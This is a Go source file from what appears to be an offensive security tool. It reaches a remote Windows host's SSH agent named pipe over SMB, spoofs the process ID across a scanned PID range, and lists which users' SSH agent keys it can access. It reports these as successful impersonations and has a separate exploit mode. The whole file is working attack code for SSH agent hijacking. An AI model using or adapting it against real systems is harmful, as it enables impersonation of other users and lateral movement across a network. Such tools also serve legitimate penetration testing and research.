package main

import (
	"errors"
	"fmt"
	"net"
	"sort"
	"strconv"
	"strings"
	"time"

	smb "github.com/TheManticoreProject/Manticore/network/smb/smb_v20/client"
	"golang.org/x/crypto/ssh"
	"golang.org/x/crypto/ssh/agent"
)

type accessibleUser struct {
	Name        string `json:"user"`
	PID         uint32 `json:"pid"`
	Fingerprint string `json:"fingerprint"`
}

const unknownUser = "Unkown User"

func accessibleUserName(user accessibleUser) string {
	if user.Name == "" || user.Name == user.Fingerprint || strings.HasPrefix(user.Name, "SHA256:") {
		return unknownUser
	}
	return displayIdentity(user.Name)
}

func impersonationResult(user accessibleUser) string {
	if user.Name == user.Fingerprint {
		return fmt.Sprintf("Successfully accessed the agent through PID %d and retrieved public key %s", user.PID, user.Fingerprint)
	}
	return fmt.Sprintf("Successfully impersonated %s on PID %d and retrieved agent public key %s", displayIdentity(user.Name), user.PID, user.Fingerprint)
}

func printReview(req request) {
	statusf("-> Reviewing %s as %s for %s named pipe\n", displayHost(req.Host), displayIdentity(req.Domain+`\`+req.Username), pipeName)
}

func configureAnalysis(req *request, exploit bool, scanRange string, provided map[string]bool) error {
	if exploit {
		if provided["find-users"] || provided["scan-pids"] {
			return fmt.Errorf("--find-users and --scan-pids are for analyze. Exploit uses only --pid.")
		}
		return nil
	}
	if provided["scan-pids"] && !req.FindUsers {
		return fmt.Errorf("--scan-pids requires --find-users")
	}
	if !req.FindUsers {
		return nil
	}
	var err error
	req.ScanStart, req.ScanEnd, err = parsePIDRange(scanRange)
	return err
}

func parsePIDRange(value string) (uint32, uint32, error) {
	first, last, ok := strings.Cut(value, "-")
	if !ok {
		return 0, 0, fmt.Errorf("--scan-pids must be START-END")
	}
	start, e1 := strconv.ParseUint(first, 0, 32)
	end, e2 := strconv.ParseUint(last, 0, 32)
	if e1 != nil || e2 != nil || start == 0 || start > end {
		return 0, 0, fmt.Errorf("invalid PID range %q", value)
	}
	return uint32(start), uint32(end), nil
}

func agentCommentUser(comment string) string {
	name := strings.TrimSpace(comment)
	if at := strings.LastIndex(name, "@"); at > 0 {
		name = name[:at]
	}
	return strings.TrimSpace(name)
}

func pidIdentities(c *smb.Client, pid uint32) ([]accessibleUser, error) {
	c.ProcessID = pid
	handle, err := openAgent(c)
	if err != nil {
		return nil, err
	}
	defer c.CloseFile(handle)
	keys, err := agent.NewClient(&pipeStream{client: c, handle: handle}).List()
	if err != nil {
		return nil, err
	}
	users := make([]accessibleUser, 0, len(keys))
	for _, key := range keys {
		public, err := ssh.ParsePublicKey(key.Blob)
		if err != nil {
			return nil, err
		}
		name := agentCommentUser(key.Comment)
		if name == "" {
			name = ssh.FingerprintSHA256(public)
		}
		users = append(users, accessibleUser{displayIdentity(name), pid, ssh.FingerprintSHA256(public)})
	}
	return users, nil
}

type scanUpdate struct {
	Done, Total uint64
	PID         uint32
	Users       []accessibleUser
}

func sortedUsers(byName map[string]accessibleUser) []accessibleUser {
	users := make([]accessibleUser, 0, len(byName))
	for _, u := range byName {
		users = append(users, u)
	}
	sort.Slice(users, func(i, j int) bool { return strings.ToLower(users[i].Name) < strings.ToLower(users[j].Name) })
	return users
}

func scanUsers(req request, client *smb.Client, progress func(scanUpdate)) ([]accessibleUser, error) {
	return scanPIDRange(req.ScanStart, req.ScanEnd, func(pid uint32) ([]accessibleUser, error) {
		return pidIdentities(client, pid)
	}, progress)
}

func scanPIDRange(start, end uint32, lookup func(uint32) ([]accessibleUser, error), progress func(scanUpdate)) ([]accessibleUser, error) {
	byName := map[string]accessibleUser{}
	update := scanUpdate{Total: (uint64(end)-uint64(start))/4 + 1}
	emit := func() {
		update.Users = sortedUsers(byName)
		progress(update)
	}
	emit()
	lastReport := time.Now()
	var scanErr error
	for pid := uint64(start); pid <= uint64(end); pid += 4 {
		found, err := lookup(uint32(pid))
		update.PID = uint32(pid)
		var networkError net.Error
		if errors.As(err, &networkError) || (start == end && err != nil) {
			scanErr = err
			emit()
			break
		}
		update.Done++
		changed := false
		for _, u := range found {
			id := strings.ToLower(u.Name)
			previous, ok := byName[id]
			if !ok || u.PID < previous.PID {
				byName[id] = u
				changed = true
			}
		}
		if changed || time.Since(lastReport) >= 5*time.Second || update.Done == update.Total {
			emit()
			lastReport = time.Now()
		}
	}
	return sortedUsers(byName), scanErr
}
